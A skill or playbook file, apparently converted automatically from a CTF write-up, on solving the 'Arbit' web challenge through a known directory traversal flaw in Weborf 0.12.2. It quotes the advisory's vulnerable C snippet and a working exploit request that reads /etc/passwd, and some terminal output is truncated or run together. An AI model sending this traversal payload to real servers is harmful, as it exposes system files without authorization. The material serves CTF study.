---
id: challenge-arbit-c7cbf4
name: Arbit
description: Overall difficulty for me: Very easy In this challenge, we can spawn a docker instance:
category: web
triggers: [arbit, path_traversal, guidepoint security oct 27 2022]
tools: [file, docker]
artifacts: [.txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-d582a4cf7e25
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Arbit

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-d582a4cf7e25.json` (`TECH-DE1A8E90007EE89B`)
**Source validation:** `imported`

## When to use

- Arbit
- path_traversal
- GuidePoint Security Oct 27 2022

## Steps

### 1. Find the flag

Home page: Hmm... Weborf/0.12.2. Let's search for public exploit via searchsploit: Oh! It's vulnerable to Directory Traversal. Let's mirror that txt file: 14925.txt: Let's copy and paste that payload! We found the flag! Documented artifact: Title: Weborf httpd <= 0.12.2 Directory Traversal Vulnerability Date: Sep 6, 2010 Author: Rew Link: http://galileo.dmi.unict.it/wiki/weborf/doku.php Version: 0.12.2 Tested On: Debian 5 CVE: N/A ============================================================= Weborf httpd <= 0.12.2 suffers a directory traversal vulnerability. This vulnerability could allow attackers to read arbitrary files and hak th3 plan3t. instance.c : line 240-244 ------------------------------ void modURL(char* url) { //Prevents the use of .. to access the whole filesystem <-- ORLY? strReplace(url,"../",'\0'); replaceEscape(url); ------------------------------ Exploit: GET /..%2f..%2f..%2f..%2f..%2f..%2f..%2fetc%2fpasswd =============================================================

**Expected:** ┌──(root🌸siunam)-[~/ctf/GuidePoint-Security-Oct27-2022/Web/Arbit] └─# searchsploit Weborf --------------------------------------------------------------------- --------------------------------- Exploit Title | Path --------------------------------------------------------------------- --------------------------------- weborf 0.12.2 - Directory Traversal | linux/remote/14925.txt [...] | --------------------------------------------------------------------- --------------------------------- ... ┌──(

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
